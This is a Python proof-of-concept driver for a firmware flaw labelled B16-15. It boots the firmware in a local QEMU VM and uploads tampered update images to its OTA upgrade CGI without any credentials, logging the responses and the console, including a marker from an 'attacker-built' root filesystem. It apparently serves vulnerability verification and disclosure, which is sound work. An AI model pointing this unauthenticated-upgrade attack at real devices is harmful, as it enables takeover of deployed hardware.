#!/usr/bin/env python3
"""B16-15 PoC driver (Level 1, full-system QEMU).

Mode 1 (default): boot ONE ephemeral ARM VM with the firmware's own userland in its maintenance mode (the demo.sh
branch that runs `httpd -h /webroot -p 8080`), then upload images to /cgi-bin/ota-upgrade-cgi exactly the way the
upgrade page does - a multipart/form-data POST with NO cookie, token or credentials - and record the raw HTTP
responses and the guest serial console.

Mode 2 (--boot-only): just boot the VM (e.g. with the attacker-built rootfs staged by stage.sh) and record the
serial console.

The VM is terminated in a finally block; the serial port is the only guest I/O used.
usage: vm_poc.py --cpio <guest.cpio.gz> --kernel <vmlinuz> --img <dir with *.z> --out <run dir> [--guest-cmd] [--boot-only]
"""
import argparse
import datetime
import hashlib
import http.client
import json
import os
import shlex
import socket
import subprocess as sp
import sys
import threading
import time
from pathlib import Path

GUEST_IP = "192.168.1.179"
CGI = "/cgi-bin/ota-upgrade-cgi?page=upgrade_and_reboot&action=submit"   # form action of the upgrade page
BOUNDARY = "----B16-15poc"
ORDER = ["t0_garbage", "t2_tampered_stale_crc", "t1_vendor", "t3_tampered_restamped"]
MARKER = "B16-15 POC:"
MAX_CONSOLE = 16 * 1000 * 1000


def now():
    return datetime.datetime.now().astimezone().isoformat(timespec="milliseconds")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--cpio", required=True)
    ap.add_argument("--kernel", required=True)
    ap.add_argument("--img", required=True)
    ap.add_argument("--out", required=True)
    ap.add_argument("--guest-cmd", action="store_true", help="also run a state dump on the guest console")
    ap.add_argument("--boot-only", action="store_true", help="only boot and record the console (look for the PoC marker)")
    a = ap.parse_args()
    out = Path(a.out)
    out.mkdir(parents=True, exist_ok=True)

    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    net = ("user,id=nic,restrict=on,net=192.168.1.0/24,host=192.168.1.2,"
           "hostfwd=tcp:127.0.0.1:%d-%s:8080" % (port, GUEST_IP))
    args = ["qemu-system-arm", "-name", "B16-15-poc", "-machine", "virt,highmem=off", "-cpu", "cortex-a15",
            "-m", "512", "-accel", "tcg", "-nodefaults", "-display", "none", "-monitor", "none", "-no-reboot",
            "-kernel", os.path.abspath(a.kernel), "-initrd", os.path.abspath(a.cpio),
            "-append", "console=ttyAMA0,115200 rdinit=/init panic=3",
            "-netdev", net, "-device", "virtio-net-device,netdev=nic", "-device", "virtio-rng-device",
            "-serial", "stdio"]
    (out / "argv.txt").write_text(now() + "\n" + shlex.join(args) + "\n")
    print(now(), shlex.join(args), flush=True)

    console = bytearray()
    lock = threading.Lock()
    log = open(out / "console.log", "wb")

    def reader():
        while True:
            b = vm.stdout.read1(65536)
            if not b:
                break
            with lock:
                console.extend(b)
                log.write(b)
                log.flush()

    def con(n):
        with lock:
            return bytes(console[n:])

    def request(method, path, body=None, headers=None, timeout=240):
        c = http.client.HTTPConnection("127.0.0.1", port, timeout=timeout)
        c.request(method, path, body=body, headers=headers or {})
        r = c.getresponse()
        data = r.read()
        c.close()
        return r.status, r.reason, r.getheaders(), data

    summary = {"host_port": port, "cgi": CGI, "steps": []}
    vm = sp.Popen(args, stdin=sp.PIPE, stdout=sp.PIPE, stderr=sp.STDOUT)
    threading.Thread(target=reader, daemon=True).start()
    try:
        print(now(), "pid", vm.pid, flush=True)
        start = time.monotonic()
        if a.boot_only:
            # wait until the attacker's rcS line has been printed by the guest (or 120 s)
            while time.monotonic() - start < 120 and vm.poll() is None:
                if len(console) > MAX_CONSOLE:
                    raise SystemExit("console log limit reached")
                if MARKER.encode() in con(0) and con(0).count(b"rc init done") >= 1:
                    break
                time.sleep(0.5)
            time.sleep(3)
            text = con(0).decode("latin1")
            lines = [l.strip() for l in text.replace("\r", "\n").split("\n") if MARKER in l or "rc init done" in l]
            summary["marker_lines"] = lines
            summary["marker_seen"] = any(MARKER in l for l in lines)
            summary["seconds"] = round(time.monotonic() - start, 1)
            for l in lines:
                print("    | " + l[:200], flush=True)
            (out / "marker.txt").write_text("\n".join(lines) + "\n")
            raise SystemExit(0)

        # wait for the maintenance web server: a real status line from the guest (slirp accepts the TCP connect early)
        ready = None
        last = None
        while time.monotonic() - start < 150 and vm.poll() is None:
            if len(console) > MAX_CONSOLE:
                raise SystemExit("console log limit reached")
            try:
                st, reason, hdrs, data = request("GET", "/cgi-bin/webconfig?page=upgrade", timeout=4)
                ready = (st, reason, hdrs, data)
                break
            except OSError as e:                      # ConnectionResetError / BadStatusLine / timeout
                last = repr(e)
                time.sleep(1)
        if not ready:
            raise SystemExit("maintenance httpd never answered: %s" % last)
        summary["boot_seconds"] = round(time.monotonic() - start, 1)
        summary["upgrade_page"] = {"status": ready[0], "bytes": len(ready[3]),
                                   "has_form": b"ota-upgrade-cgi" in ready[3],
                                   "no_credentials_sent": True}
        (out / "0_upgrade_page.http").write_bytes(ready[3])
        print(now(), "upgrade page: HTTP %d, %d bytes, form->ota-upgrade-cgi: %s" % (
            ready[0], len(ready[3]), summary["upgrade_page"]["has_form"]), flush=True)
        time.sleep(2)

        for name in ORDER:
            p = os.path.join(a.img, name + ".z")
            if not os.path.exists(p):
                continue
            data = open(p, "rb").read()
            body = (("--%s\r\n" % BOUNDARY).encode()
                    + ('Content-Disposition: form-data; name="filename"; filename="%s.z"\r\n' % name).encode()
                    + b"Content-Type: application/octet-stream\r\n\r\n" + data
                    + ("\r\n--%s--\r\n" % BOUNDARY).encode())
            c0 = len(con(0))
            t0 = time.monotonic()
            err = None
            try:
                st, reason, hdrs, resp = request("POST", CGI, body=body, timeout=300)
            except OSError as e:
                st, reason, hdrs, resp, err = None, None, [], b"", repr(e)
            dt = round(time.monotonic() - t0, 1)
            time.sleep(1.5)
            text = con(c0)
            (out / (name + ".http")).write_bytes(resp)
            (out / (name + ".console.txt")).write_bytes(text)
            step = {"image": name, "bytes": len(data), "sha256": hashlib.sha256(data).hexdigest(),
                    "status": st, "reason": reason, "response_bytes": len(resp), "seconds": dt,
                    "headers": dict((k.lower(), v) for k, v in hdrs), "error": err,
                    "response_text": resp.decode("latin1").strip()[:1500],
                    "console_text": text.decode("latin1").replace("\r", "").strip()[:1500],
                    "request_headers_sent": ["Host", "Accept-Encoding: identity", "Content-Length",
                                             "Content-Type: multipart/form-data; boundary=%s" % BOUNDARY]}
            summary["steps"].append(step)
            print(now(), "%-26s %9d B -> HTTP %s in %ss" % (name, len(data), st, dt), flush=True)
            for line in resp.decode("latin1").split("\n"):
                if line.strip():
                    print("    | " + line.strip()[:200], flush=True)
            time.sleep(1)

        if a.guest_cmd:
            c0 = len(con(0))
            script = ("echo; echo '=== GUEST BEGIN ==='; cat /proc/mtd; echo \"mtd nodes: $(ls /dev/mtd* 2>&1)\"; "
                      "echo \"postdetect=$(cat /var/run/postdetect)\"; netstat -ltn 2>/dev/null | grep ':8080'; "
                      "ps | grep -E 'httpd|ota'; echo '=== GUEST END ==='\n")
            vm.stdin.write(script.encode())
            vm.stdin.flush()
            end = time.monotonic() + 25
            while time.monotonic() < end and b"=== GUEST END ===" not in con(c0) and vm.poll() is None:
                time.sleep(0.5)
            time.sleep(1)
            (out / "guest_state.console.txt").write_bytes(con(c0))
    finally:
        if vm.poll() is None:
            vm.terminate()
            try:
                vm.wait(timeout=8)
            except sp.TimeoutExpired:
                vm.kill()
                vm.wait()
        log.close()
        summary["qemu_exit"] = vm.returncode
        summary["console_bytes"] = len(console)
        summary["finished"] = now()
        (out / "summary.json").write_text(json.dumps(summary, indent=1) + "\n")
        print(now(), "exit", vm.returncode, flush=True)


if __name__ == "__main__":
    sys.exit(main())
